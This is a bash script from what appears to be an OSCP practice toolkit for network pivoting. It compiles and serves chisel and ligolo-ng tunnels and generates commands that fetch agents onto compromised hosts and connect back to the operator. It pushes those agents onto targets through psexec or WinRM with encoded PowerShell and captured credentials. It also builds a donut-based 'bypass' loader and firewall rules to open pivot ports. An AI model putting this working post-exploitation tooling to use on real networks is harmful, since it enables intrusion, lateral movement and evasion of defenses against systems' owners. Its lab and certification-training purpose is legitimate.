#!/bin/bash
SCRIPTDIR=$(dirname "${BASH_SOURCE[0]}")
# shellcheck source=~/oscp/scripts/common/network.sh
source $SCRIPTDIR/network.sh

get_chisel() {
    if [[ ! -z "$1" ]]; then
        chisel_file="$1"
    fi
    if [[ -z "$chisel_file" ]]; then
        chisel_file="windows_amd64"        
    fi
    if [[ -z $chisel_version ]]; then
        chisel_version="1.12.0"
    fi
    local chisel_url="https://github.com/jpillora/chisel/releases/expanded_assets/v$chisel_version"
    local chisel_assets=$(curl -s $chisel_url | grep -oP 'href="\K[^"]+')    
    while read -r line ; do
        if [[ $line == *$chisel_file* && $line == *gz* ]] ; then            
            wget -q https://github.com$line -O "chisel_$chisel_file"'.gz'
            gunzip "chisel_$chisel_file"'.gz'
            if [[ $chisel_file == "windows"* ]] ; then
                mv "chisel_$chisel_file" chisel.exe
            else
                mv "chisel_$chisel_file" chisel
                chmod +x chisel
            fi
        fi
    done <<< "$chisel_assets"
}

download_chisel() {
    compile_chisel "$1" "$2"
}

compile_chisel() {
    local go_version=$1
    if [[ -z "$go_version" ]]; then
        go_version="1.27" 
    fi
    local chisel_version=$2
    if [[ -z "$chisel_version" ]]; then
        chisel_version="1.12.0"
    fi
    echo "Compiling chisel with Go version: $go_version and Chisel version: $chisel_version"
    if [[ -z $chisel_file ]] || [[ $chisel_file == *"exe"* ]] || [[ $chisel_file == *"dll"* ]]; then
        chisel_file="chisel"
    fi
    local chisel_additional_options="-o $chisel_file ." 
    local go_build="go build"
    if [[ ! -z "$chisel_windows" && "$chisel_windows" == "true" ]]  || [[ ! -z "$chisel_type" && "$chisel_type" == "windows" ]]; then
        echo "Building chisel for Windows..."
        env_options="-e GOOS=windows -e GOARCH=amd64"
        chisel_file="chisel.exe"
        chisel_additional_options="-ldflags=\"-s -w\" -o $chisel_file ."
    fi
    if [[ -z $golang_image ]]; then
        golang_image="golang"
    fi
    local chisel_subfolder=""
    if [[ ! -z "$chisel_type" ]] && [[ "$chisel_type" == "dll" ]] ; then
        set_chisel_winlib_go
        env_options="-e GOOS=windows -e GOARCH=amd64 -e CGO_ENABLED=1"
        chisel_file=chisel.dll
        chisel_subfolder="winlib/"
        chisel_additional_options="-buildmode=c-shared -o $chisel_file ./winlib"
        golang_image=ghcr.io/x1unix/docker-go-mingw/go-mingw
        main_go_file="chisel-$chisel_version/main.go"
        backup_go_file="chisel-$chisel_version/main.go.bak"
        go_build="go mod tidy && go build"
    fi  
    echo "Inside compilation, chisel_file: $chisel_file"
    if [[ -f "$chisel_file" ]]; then
        echo "Chisel binary already exists, skipping compilation."
        return 1
    fi
    local chisel_src="https://github.com/jpillora/chisel/archive/refs/tags/v$chisel_version.tar.gz"
    local chisel_tar="chisel-$chisel_version.tar.gz"
    if [[ ! -f "$chisel_tar" ]]; then
        wget -q $chisel_src -O $chisel_tar
    fi
    if [[ ! -f "chisel-$chisel_version/main.go" ]]; then
        echo "Chisel main.go not found, extracting from tar..."
        tar xvf $chisel_tar
        sed -i 's/0\.0\.0-src/'$chisel_version'/g' chisel-$chisel_version/share/version.go 
    fi
    if [[ ! -z "$chisel_type" ]] && [[ "$chisel_type" == "dll" ]] ; then
        if [[ ! -f "$backup_go_file" ]]; then
            mv "$main_go_file" "$backup_go_file"
        fi
        temp_go_file="chisel-$chisel_version/temp.go"
        cp "$backup_go_file" "$main_go_file"
    fi
    local docker_cmd="docker run -it --rm  -v $(pwd)/chisel-$chisel_version:/opt/chisel -w /opt/chisel $env_options $golang_image:$go_version bash -c \"$go_build $chisel_additional_options\""
    echo "$docker_cmd"
    eval $docker_cmd
    cp chisel-$chisel_version/${chisel_file} $chisel_file
    echo "Chisel compilation finished, chisel_file: $chisel_file"
}

set_chisel_winlib_go() {

    if [[ ! -d "chisel-$chisel_version" ]]; then
        echo "Chisel source directory not found, creating it..."
    fi
    if [[ ! -d "chisel-$chisel_version/winlib" ]]; then
        mkdir -p "chisel-$chisel_version/winlib"
    fi        
    cp $SCRIPTDIR/../go/winlib.go "chisel-$chisel_version/winlib/winlib.go"

}
start_chisel_server() {
    if [ ! -f "chisel" ]; then
        echo "Chisel binary not found. Please compile or download it first."
        return 1
    fi
    if [[ ! -z "$1" ]]; then
        chisel_server_ip=$1
    fi
    if [ -z "$chisel_server_port" ]; then
        chisel_server_port=443
    fi
    if [ -z "$chisel_server_ip" ]; then
        chisel_server_ip=$(get_host_ip)
    fi
    if [ -z "$chisel_server_options" ]; then
        chisel_server_options="--reverse"
    fi
    if pgrep -f "chisel server"; then
        echo "Chisel server is already running."
        return 0
    fi
    echo "Starting Chisel server on port $chisel_server_port... with $chisel_server_options"
    ./chisel server --port $chisel_server_port $chisel_server_options 2>&1 | tee -a $log_dir/chisel.log &
}


stop_chisel_server() {
    if pgrep -f "chisel server"; then
        echo "Stopping Chisel server..."
        pkill -f "chisel server"
    else
        echo "No Chisel server is running."
    fi
}

get_kill_chisel_command(){
    local cmd=""
    if [[ ! -z "$chisel_windows" && "$chisel_windows" == "true" ]] || [[ ! -z "$chisel_type" && "$chisel_type" == "windows" ]] ; then
        cmd="Get-Process -Name chisel.exe | Stop-Process -Force;"
    else
        cmd="pkill -f 'chisel client'; pkill -f 'chisel server'"
    fi
    echo "$cmd"
}

get_chisel_server_command() {
    if [[ -z $chisel_windows_folder_path ]]; then
        chisel_windows_folder_path='C:\Windows\Temp\'
    fi
    chisel_file="chisel"
    if [[ ! -z "$chisel_server_os" ]] && [[ "$chisel_server_os" == "windows" ]] ; then
        chisel_file=$chisel_windows_folder_path'chisel.exe'
        generate_windows_download "chisel.exe" "$chisel_file"
        if [[ -z $chisel_powershell ]]; then
            chisel_powershell=true
        fi
    else
        chisel_file="./"$chisel_file
    fi
    if [ -z "$chisel_server_options" ]; then
        chisel_server_options="--reverse"
    fi
    if [[ -z $chisel_background ]]; then
        chisel_background=true
    fi   
    if [[ ! -z "$chisel_background" ]] && [[ "$chisel_background" == "true" ]] ; then
        if [[ ! -z "$chisel_powershell" ]] && [[ "$chisel_powershell" == "true" ]] ; then
            echo 'Start-Process -FilePath "'$chisel_file'" -ArgumentList "server","--port","'$chisel_server_port'", "'$chisel_server_options'"'
            return 0
        elif [[ ! -z "$chisel_windows" ]] && [[ "$chisel_windows" == "true" ]] ; then
            echo "cmd /c 'start /b  $chisel_file server --port $chisel_server_port $chisel_server_options';"
            return 0
        else
            chisel_server_options+=" &"
        fi
    fi
    echo $chisel_file server --port $chisel_server_port $chisel_server_options 

}

get_chisel_client_commands() {
    local chisel_client_options=$1
    if [ ! -z "$chisel_client_options" ]; then
        chisel_client_options+=" "
    fi
    if [[ -z "$chisel_file" ]]; then
        chisel_file="chisel"
    fi
    echo "Inside get_chisel_client_commands, Chisel file: $chisel_file"
    set_windows_temp_dir
    set_linux_temp_dir
    local chisel_file_local
    if [[ -z $chisel_windows_folder_path ]]; then
        chisel_windows_folder_path="$temp_dir\\"
    fi
    if [[ ! -z "$chisel_windows" && "$chisel_windows" == "true" ]]  || [[ ! -z "$chisel_type" && "$chisel_type" == "windows" ]]; then
        chisel_file_local=${chisel_windows_folder_path}${chisel_file}
        generate_windows_download "$chisel_file"
        if [[ -z $chisel_powershell ]]; then
            chisel_powershell=true
        fi
    else
        chisel_powershell=false
        local chisel_file_local=$linux_temp_dir/$chisel_file
        generate_linux_download "$chisel_file"
        echo "chmod a+x $chisel_file_local"
    fi
    if [[ -z "$chisel_server_ip" ]]; then
        if pgrep -f "chisel server" > /dev/null; then
            chisel_server_ip=$(get_host_ip)
        else
            echo "Chisel server is not running. Please start it first."
            return 1
        fi
    fi
    if [ -z "$chisel_server_port" ]; then
        chisel_server_port=$(ps -ef | grep "chisel server" | grep -v grep | grep -oP ' --port \K[0-9]+' )
        if [ -z "$chisel_server_port" ]; then
            echo "Chisel server port is not set. Please start the server first."
            return 1
        fi
    fi
    #currently always assume we are using the http server in reverse
    if [[ -z $chisel_client_reverse ]] || [[ $chisel_client_reverse == "true" ]]; then
        chisel_client_options+="R:"
    fi
    if [ -z "$chisel_local_interface" ]; then
        chisel_local_interface=127.0.0.1
    fi
    chisel_client_options+="$chisel_local_interface"':'
    if [ -z "$chisel_local_port" ]; then
        chisel_local_port=1080        
    fi
    chisel_client_options+="$chisel_local_port:"
    if [ ! -z "$chisel_remote_host" ]; then
        chisel_client_options+="$chisel_remote_host:"
    fi
    if [ ! -z "$chisel_remote_port" ]; then
        chisel_client_options+="$chisel_remote_port"
    fi
    if [ -z "$chisel_remote_host" ] && [ -z "$chisel_remote_port" ]; then
        chisel_client_options+="socks"
    fi
    if [ -z "$chisel_client_protocol" ]; then
        chisel_client_protocol="tcp"
    fi
    if [[ "$chisel_client_options" != *socks* ]]; then    
        chisel_client_options+="/$chisel_client_protocol"
    fi
    if [[ -z $chisel_background ]]; then
        chisel_background=true
    fi

    if [[ ! -z "$chisel_background" ]] && [[ "$chisel_background" == "true" ]] ; then
        if [[ ! -z "$chisel_powershell" ]] && [[ "$chisel_powershell" == "true" ]] ; then
            cp $SCRIPTDIR/../ps1/run_command.ps1 .
            sed -i -E "s/\{process_name\}/chisel\.exe/g" run_command.ps1
            argument_list="client $chisel_server_ip:$chisel_server_port $chisel_client_options"
            argument_list=$(escape_sed "$argument_list")
            sed -i -E "s/\{argument_list\}/$argument_list/g" run_command.ps1
            if [[ ! -z "$domain" ]]; then
                sed -i -E "s/\{username\}/$domain\\\\$username/g" run_command.ps1
            else
                sed -i -E "s/\{username\}/$username/g" run_command.ps1
            fi
            sed -i -E "s/\{password\}/$password/g" run_command.ps1
            local command='Start-Process -FilePath "'$chisel_file'" -ArgumentList "client", "'$chisel_server_ip':'$chisel_server_port'", "'$chisel_client_options'"'
            command=$(escape_sed "$command")
            sed -i -E "s/\{run_command\}/$command/g" run_command.ps1
            command=$(cat run_command.ps1)
            command=$(minimize_script "$command")
            echo "$command"
            return 0
        elif [[ ! -z "$chisel_windows" ]] && [[ "$chisel_windows" == "true" ]] ; then
            echo "cmd /c 'start /b  $chisel_file_local client $chisel_server_ip:$chisel_server_port $chisel_client_options';"
            return 0
        else
            chisel_client_options+=" &"
        fi
    fi
    local final_command="$chisel_file_local client $chisel_server_ip:$chisel_server_port $chisel_client_options"
    echo "$final_command" >> $log_dir/chisel.log
    echo "$final_command"
    client_chisel_command="$final_command"
}

wait_for_chisel_client_connect() {
    if [ -z "$chisel_local_port" ]; then
        chisel_local_port=1080
    fi
    local timeout=$1
    if [ -z "$timeout" ]; then
        timeout=30
    fi
    echo "Waiting for Chisel client to connect..."
    local end_time=$((SECONDS + timeout))
    while [ $SECONDS -lt $end_time ]; do
        if ss -ntplu | grep -q ":$chisel_local_port"; then
            ss -ntplu | grep ":$chisel_local_port"
            return 0
        fi
        sleep 1
    done
    echo "Chisel client did not connect within $timeout seconds."
    return 1
}

is_chisel_client_connected() {
    if [ -z "$chisel_local_port" ]; then
        chisel_local_port=1080
    fi
    if ss -ntpl | grep -q ":$chisel_local_port.*chisel"; then
        echo "Chisel client is connected on port $chisel_local_port."
        return 0
    else
        echo "Chisel client is not connected on port $chisel_local_port."
        return 1
    fi
}

configure_proxychains() {
    if [[ ! -z "$1" ]]; then
        proxy_target=$1
    fi
    if [[ -z "$proxy_target" ]]; then
        echo "Proxy target must be set."
        return 1
    fi
    if [[ ! -z "$2" ]]; then
        proxy_port=$2
    fi
    if [[ -z "$proxy_port" ]]; then
        echo "Proxy port must be set."
        return 1
    fi
    if [[ -z $proxy_type ]]; then
        proxy_type="socks5"
    fi
    if [[ -z $proxychains_conf_file ]]; then
        proxychains_conf_file="$HOME/.proxychains/proxychains.conf"
    fi
    if [[ ! -f "$proxychains_conf_file" ]]; then
        echo "Proxychains configuration file not found at $proxychains_conf_file. Please install proxychains and create the configuration file."
        return 1
    fi
    configured=$(cat "$proxychains_conf_file" | grep "^$proxy_type" | grep "$proxy_target" | grep "$proxy_port") 
    if [[ -z "$configured" ]]; then
        sed -i -E '/^socks.*/d' "$proxychains_conf_file"
        sed -i -E '/^http.*/d' "$proxychains_conf_file"
        echo "Configuring proxychains for $proxy_target:$proxy_port"
        echo "$proxy_type $proxy_target $proxy_port" | tee -a "$proxychains_conf_file" > /dev/null
    else
        echo "Proxychains already configured for $proxy_target:$proxy_port"
    fi
    echo "Proxy configured for $proxy_target:$proxy_port"
    proxy_option="--proxy $proxy_type://$proxy_target:$proxy_port"

}

configure_proxychains_chisel() {
    if is_chisel_client_connected; then
        configure_proxychains "$chisel_local_interface" "$chisel_local_port"
        use_proxychain=true
    fi
}

if [[ "${BASH_SOURCE[0]}" == "${0}" ]]; then
    
    if [[ "$1" == "get_chisel" ]]; then
        get_chisel "$2"
        exit 0
    elif [[ "$1" == "compile_chisel" ]]; then
        compile_chisel "$2" "$3"
        exit 0
    elif [[ "$1" == "start_chisel_server" ]]; then
        start_chisel_server "$2"
        exit 0
    elif [[ "$1" == "stop_chisel_server" ]]; then
        stop_chisel_server
        exit 0
    elif [[ "$1" == "get_chisel_client_commands" ]]; then
        get_chisel_client_commands "$2"
        exit 0
    fi
    echo "Usage: $0 {get_chisel|compile_chisel [go_version] [chisel_version]|start_chisel_server [port]|stop_chisel_server}"
fi

configure_chisel_for_ad_pivot() {
    if configure_chisel_for_reverse; then
        configure_proxychains_chisel
    fi
}


run_chisel_command_psexec() {
    if [[ -z $chisel_command ]]; then
       echo "Chisel client command is not set."
       return 1 
    fi
    if [[ -z $target_ip ]]; then
         echo "Target IP is not set. Assuming not neccesary to set via this function"
         return 1
    fi
    if [[ -z $automatic_connect_chisel ]]; then
        automatic_connect_chisel=true
    fi
    if [[ -z $automatic_connect_chisel_type ]]; then
        automatic_connect_chisel_type="psexec"
    fi
    if [[ $automatic_connect_chisel == "true" ]] && [[ $automatic_connect_chisel_type == "psexec" ]]; then
        cmd=$(encode_powershell "$chisel_command")
        run_cmd=true
        run_impacket_psexec
    elif [[ $automatic_connect_chisel == "true" ]] && [[ $automatic_connect_chisel_type == "winrm" ]]; then
        cmd=$(minimize_script "$chisel_command")
        cmd=$(encode_powershell "$cmd")
        run_cmd=true
        netexec_protocol="winrm"
        run_netexec
    else
        echo "Automatic chisel connection is disabled. Please run the the commands manually"
    fi

}

compile_and_start_chisel_server() {
    echo "Compiling and starting chisel server..."
    compile_chisel > >(tee -a $log_dir/chisel.log) 2>&1
    if [[ -z $chisel_client_os ]]; then
        chisel_type="windows"
        echo "Chisel Windows build is enabled."
    else
        chisel_type="$chisel_client_os"
        echo "Chisel $chisel_client_os build is enabled."
    fi
    if [[ ! -z $chisel_client_chisel_file ]]; then
        chisel_file=$chisel_client_chisel_file
    fi
    if [[ ! -z $chisel_client_env_options ]]; then
        local env_options=$chisel_client_env_options
    fi
    echo "Compiling chisel client"
    compile_chisel > >(tee -a $log_dir/chisel.log) 2>&1
    start_chisel_server 2>&1 | tee -a $log_dir/chisel.log
}

configure_chisel_client() {
    get_chisel_client_commands
    chisel_command=$client_chisel_command
    if ! is_chisel_client_connected; then
        echo "Chisel client is not connected. Trying to connect..."
        run_chisel_command_psexec
        if ! is_chisel_client_connected; then
            echo "Chisel client failed to connect."
            return 1
        fi
    fi
}
#chisel forward
#which shares <remote-host>:<remote-port> from the server 
#to the client as <local-host>:<local-port>
#typically for exposing services on the server to the remote client

configure_chisel_for_forward() {

    compile_and_start_chisel_server
    chisel_client_reverse=false
    configure_chisel_client    
    if ! is_chisel_forward_port_connected; then
        echo "Failed to configure chisel client"
        return 1
    fi
}

#reverse port forwarding, sharing <remote-host>:<remote-port>
#from the client to the server's <local-interface>:<local-port>
#typically to expose remote services as a local service

configure_chisel_for_reverse() {

    compile_and_start_chisel_server
    chisel_client_reverse=true
    configure_chisel_client

}

is_chisel_forward_port_connected() {
    local proxychain_command=""
    if [[ ! -z "$use_proxychain" ]] && [[ "$use_proxychain" == "true" ]]; then
        echo "Runnin port check with proxychains"
        proxychain_command="proxychains -q "
    fi
    if $proxychain_command nc -z -w 1 $chisel_local_interface $chisel_local_port; then
        echo "Chisel forward port is connected."
        return 0
    else
        echo "Chisel forward port is not connected."
        return 1
    fi
}

configure_chisel_for_http() {

    chisel_remote_host=$http_ip
    chisel_remote_port=$http_port
    chisel_local_interface=$1
    chisel_local_port=$2
    if [[ -z $chisel_local_port ]]; then
        echo "Chisel local port is not set."
        echo "This should be the port on the client"
        return 1
    fi
    if [[ -z $chisel_local_interface ]]; then
        echo "Chisel local interface is not set."
        echo "This should be the interface on the client"
        return 1
    fi
    configure_chisel_for_forward
    configure_http_to_use_chisel
}

is_chisel_client_running() {
    if pgrep -f "chisel client $chisel_server_ip:$chisel_server_port.*$chisel_local_interface:$chisel_local_port" > /dev/null; then
        echo "Chisel client is running."
        return 0
    else
        echo "Chisel client is not running."
        return 1
    fi

}

is_chisel_http_connected() {    
    #echo 'ss -ntp | grep -E -q "'$chisel_server_ip'\\]{0,1}:'$chisel_server_port'.*chisel"'
    if ss -ntp | grep -q -E "$chisel_server_ip\\]{0,1}:$chisel_server_port.*chisel"; then
        echo "Chisel client for http is connected $chisel_server_ip:$chisel_server_port."
        return 0
    else
        echo "Chisel client for http is not connected on port $chisel_server_ip:$chisel_server_port."
        return 1
    fi
}

configure_http_to_use_chisel() {
    if is_chisel_forward_port_connected; then
        echo "Chisel client for http is already connected, skipping http configuration"
        http_port=$chisel_local_port
        http_ip=$chisel_local_interface
        echo "All downloads will use http://$http_ip:$http_port"        
    fi

}

configure_shell_for_chisel() {
    chisel_local_port=$host_port
    chisel_remote_port=$host_port
    get_chisel_client_commands
    chisel_client_command=$(get_chisel_client_commands)
    if is_chisel_client_running; then
        echo "Chisel client $chisel_client_command is already running, skipping start"
    else
        eval $chisel_client_command >> $log_dir/chisel.log 2>&1
    fi
    host_ip=$chisel_local_interface
}


run_ligolo() {
    download_ligolo
    echo "Running Ligolo setup."
    if ip -d link show dev ligolo | grep $USER; then
        echo "Ligolo interface already exists."
    else
        echo "Creating Ligolo interface."
        sudo /usr/bin/ip tuntap add user $USER mode tun ligolo
        sudo /usr/bin/ip link set ligolo up
    fi
    if ip -d link show dev ligolo_2nd | grep $USER; then
        echo "Ligolo 2nd interface already exists."
    else
        echo "Creating Ligolo 2nd interface."
        sudo /usr/bin/ip tuntap add user $USER mode tun ligolo_2nd
        sudo /usr/bin/ip link set ligolo_2nd up
    fi
    if pgrep -f "/tmp/proxy -selfcert" > /dev/null; then
        echo "Ligolo proxy is already running."
    else
        cp ./proxy /tmp/proxy
        sudo /tmp/proxy -selfcert
    fi
}


ligolo_add_route() {
    local route="$1"
    local ligolo_interface="ligolo"
    if [[ -z "$route" ]]; then
        if [[ -z $ligolo_double_pivot ]] || [[ "$ligolo_double_pivot" != "true" ]]; then
            echo "No route specified for ligolo."
            if [[ -z $internal_subnet ]]; then
                echo "No internal_subnet specified."
                return
            fi
            route=$internal_subnet.0/24
            echo "Defaulting to route $route"
        else
            echo "No route specified for double pivot."
            if [[ -z $internal_subnet_02 ]]; then
                echo "No internal_subnet_02 specified for double pivot."
                return
            fi
            route=$internal_subnet_02.0/24
            echo "Defaulting to route $route"
            ligolo_interface="ligolo_2nd"
        fi
    fi
    echo "Adding route $route to Ligolo interface $ligolo_interface"
    if sudo /usr/bin/ip route show | grep -q "$route"; then
        echo "Route $route already exists."
    else
        sudo /usr/bin/ip route add "$route" dev "$ligolo_interface"
    fi
}

download_ligolo() {
    echo "Downloading Ligolo components."
    local ligolo_version="0.9.2"
    local ligolo_proxy="https://github.com/nicocha30/ligolo-ng/releases/download/v$ligolo_version/ligolo-ng_proxy_${ligolo_version}_linux_amd64.tar.gz"
    local ligolo_agent="https://github.com/nicocha30/ligolo-ng/releases/download/v$ligolo_version/ligolo-ng_agent_${ligolo_version}_linux_amd64.tar.gz"
    local ligolo_windows_agent="https://github.com/nicocha30/ligolo-ng/releases/download/v$ligolo_version/ligolo-ng_agent_${ligolo_version}_windows_amd64.zip"
    if [[ ! -f "proxy" ]]; then
        wget -O ligolo-ng_proxy.tar.gz "$ligolo_proxy"
        tar -xzf ligolo-ng_proxy.tar.gz
    fi
    if [[ ! -f "ligolo-ng_agent.tar.gz" ]]; then
        wget -O ligolo-ng_agent.tar.gz "$ligolo_agent"
        tar -xzf ligolo-ng_agent.tar.gz
    fi
    if [[ ! -f "ligolo-ng_agent_windows.zip" ]]; then
        wget -O ligolo-ng_agent_windows.zip "$ligolo_windows_agent"
        unzip -o ligolo-ng_agent_windows.zip
    fi

}

get_ligolo_agent_commands_windows() {
    get_ligolo_agent_commands
}

get_ligolo_agent_commands() {
    set_windows_temp_dir
    if [[ -z "$ligolo_proxy_host" ]]; then
        ligolo_proxy_host=$(get_host_ip)
    fi
    get_ligolo_proxy_port
    local command="$temp_dir\\agent.exe --connect $ligolo_proxy_host:$ligolo_proxy_port --ignore-cert"    
    generate_windows_download "agent.exe" "$temp_dir\\agent.exe"
    echo "$command"
    agent_command="$command"
}


get_ligolo_proxy_port() {
    if [[ -z "$ligolo_double_pivot" ]] || [[ "$ligolo_double_pivot" != "true" ]]; then
        ligolo_proxy_port=$(sudo ss -tnlp | grep "\"proxy\"" | awk '{print $4}' | sed -E 's/.*:([0-9]+)$/\1/')
        echo "Ligolo proxy is running on port $ligolo_proxy_port"
    else
        echo "Ligolo proxy is running in double pivot mode,"
        echo "Ligolo port is now $ligolo_proxy_port"
    fi
}

get_ligolo_agent_commands_linux() {
    if [[ -z "$ligolo_proxy_host" ]]; then
        ligolo_proxy_host=$(get_host_ip)
    fi    
    get_ligolo_proxy_port
    agent_command="/tmp/agent --connect $ligolo_proxy_host:$ligolo_proxy_port --ignore-cert &"
    local command=$(generate_linux_download "agent" "/tmp/agent")
    command+="; chmod +x /tmp/agent;"
    command+="$agent_command"
    echo "$command"
}

get_ligolo_proxy_commands() {
    echo 'session'
    echo 'tunnel_start'
}

ligolo_agent_bypass() {
    local target_binary="agent.exe"
    local agent_command
    get_ligolo_agent_commands_windows
    agent_command=$(echo "$agent_command" | sed -E 's/.*\\agent.exe//')
    local target_binary_arguments="$agent_command"
    create_donut_bypass
    get_command_hidden_instance
}

perform_pivot() {
    perform_pivot_ligolo "$1"
}

perform_pivot_ligolo() {
    if [[ -z "$pivot_agent_os" ]]; then
        pivot_agent_os="linux"
        echo "Pivot agent OS not specified, defaulting to linux."
    fi
    run_ligolo    
    if [[ "$pivot_agent_os" == *"linux"* ]]; then
        get_ligolo_agent_commands_linux
    fi
    if [[ "$pivot_agent_os" == *"windows"* ]]; then
        get_ligolo_agent_commands_windows
        ligolo_agent_bypass
    fi
    get_ligolo_proxy_commands
    if [[ -z $pivot_agent_ip ]]; then
        echo "Pivot agent IP not specified, unable to determine if connected"
        exit 1
    fi
    echo "pivot_agent_ip: $pivot_agent_ip, ligolo_proxy_port: $ligolo_proxy_port"
    if [[ -z $pivot_connected_ip ]]; then
        pivot_connected_ip=$pivot_agent_ip
        echo "Pivot connected IP not specified. Using default agent ip"
    fi    
    if [[ -z "$ligolo_proxy_port" ]]; then
        echo "Ligolo proxy port not found, unable to determine if connected"
        exit 1
    fi
    if ss -tpn | grep "$pivot_agent_ip" | grep ":$ligolo_proxy_port"; then
        echo "Pivot agent is connected to Ligolo proxy."
    else
        echo "Pivot agent is not connected to Ligolo proxy."
        exit 1
    fi
    ligolo_add_route "$1"

}

perform_2nd_pivot() {
    echo "Performing 2nd pivot"
    if [[ -z $target_pivot_ip ]]; then
        echo "Target pivot IP not specified"
        exit 1
    fi
    if [[ -z $target_pivot_port ]]; then
        target_pivot_port=11602
        echo "Target pivot port not specified, defaulting to $target_pivot_port"
    fi
    enable_firewall_rule
    get_ligolo_proxy_port
    echo "Target pivot IP: $target_pivot_ip, Target pivot port: $target_pivot_port"
    echo "IMPORTANT, run the following command on the Ligolo proxy to set up the listener:"
    echo 'listener_add --addr 0.0.0.0:'"$target_pivot_port --to 127.0.0.1:$ligolo_proxy_port"
    ligolo_proxy_port=$target_pivot_port
    local ligolo_double_pivot=true
    ligolo_proxy_host=$target_pivot_ip
    if [[ "$pivot_agent_os" == *"linux"* ]]; then
        get_ligolo_agent_commands_linux
    fi
    if [[ "$pivot_agent_os" == *"windows"* ]]; then
        get_ligolo_agent_commands_windows
        ligolo_agent_bypass
    fi    
    ligolo_add_route
    echo 'tunnel_start --tun ligolo_2nd'

}

enable_firewall_rule() {
    if [[ -z $target_pivot_ip ]]; then
        echo "Target pivot IP not specified"
        return 1
    fi
    if [[ -z $target_pivot_port ]]; then
        echo "Target pivot port not specified"
        return 1
    fi
    echo "Enabling firewall rule. Run it on $target_pivot_ip"
    echo "New-NetFirewallRule -DisplayName 'Allow Ligolo' -Direction Inbound -Action Allow -Protocol TCP -LocalPort $target_pivot_port"
    echo "sudo iptables -I INPUT 1 -p tcp --dport $target_pivot_port -j ACCEPT"
}